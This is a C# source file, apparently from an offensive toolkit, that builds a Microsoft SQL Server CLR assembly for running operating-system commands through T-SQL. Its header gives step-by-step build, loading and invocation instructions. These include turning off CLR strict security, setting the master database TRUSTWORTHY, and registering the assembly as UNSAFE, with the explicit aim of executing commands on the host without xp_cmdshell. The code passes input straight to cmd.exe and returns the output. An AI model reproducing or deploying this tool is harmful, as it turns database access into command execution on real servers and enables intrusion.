/*
 * clr_assembly.cs — MSSQL CLR assembly: command execution via T-SQL.
 *
 * USE WHEN: you have CONTROL on a database (or sysadmin), and want to
 * execute commands on the SQL Server host without xp_cmdshell. Requires
 * `sp_configure 'clr enabled', 1` and TRUSTWORTHY ON (or signed assembly).
 *
 * BUILD (on Windows or Linux with mono):
 *   csc /target:library /out:cmd_exec.dll clr_assembly.cs
 *   # or: mcs -target:library -out:cmd_exec.dll clr_assembly.cs
 *
 * LOAD INTO MSSQL:
 *   USE master;
 *   EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
 *   EXEC sp_configure 'clr enabled', 1; RECONFIGURE;
 *   EXEC sp_configure 'clr strict security', 0; RECONFIGURE;  -- 2017+
 *   ALTER DATABASE master SET TRUSTWORTHY ON;
 *
 *   -- Hex-encode cmd_exec.dll then:
 *   CREATE ASSEMBLY cmd_exec
 *     FROM 0x4D5A...   -- replace with full hex of cmd_exec.dll
 *     WITH PERMISSION_SET = UNSAFE;
 *
 *   CREATE PROCEDURE dbo.cmd_exec @cmd NVARCHAR(4000)
 *     AS EXTERNAL NAME cmd_exec.StoredProcedures.cmd_exec;
 *
 * INVOKE:
 *   EXEC dbo.cmd_exec 'whoami';
 *
 * HEX HELPER (PowerShell):
 *   ('0x' + ((Get-Content cmd_exec.dll -Encoding Byte | %{ '{0:X2}' -f $_ }) -join ''))
 */

using System;
using System.Data;
using System.Diagnostics;
using System.IO;
using Microsoft.SqlServer.Server;
using System.Data.SqlTypes;

public partial class StoredProcedures
{
    [Microsoft.SqlServer.Server.SqlProcedure]
    public static void cmd_exec(SqlString cmd)
    {
        var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd.Value)
        {
            UseShellExecute        = false,
            RedirectStandardOutput = true,
            RedirectStandardError  = true,
            CreateNoWindow         = true
        };

        using (var p = Process.Start(psi))
        {
            string stdout = p.StandardOutput.ReadToEnd();
            string stderr = p.StandardError.ReadToEnd();
            p.WaitForExit();

            var record = new SqlDataRecord(new SqlMetaData("output", SqlDbType.NVarChar, 4000));
            SqlContext.Pipe.SendResultsStart(record);
            record.SetString(0, stdout + (string.IsNullOrEmpty(stderr) ? "" : "\nERR: " + stderr));
            SqlContext.Pipe.SendResultsRow(record);
            SqlContext.Pipe.SendResultsEnd();
        }
    }
}
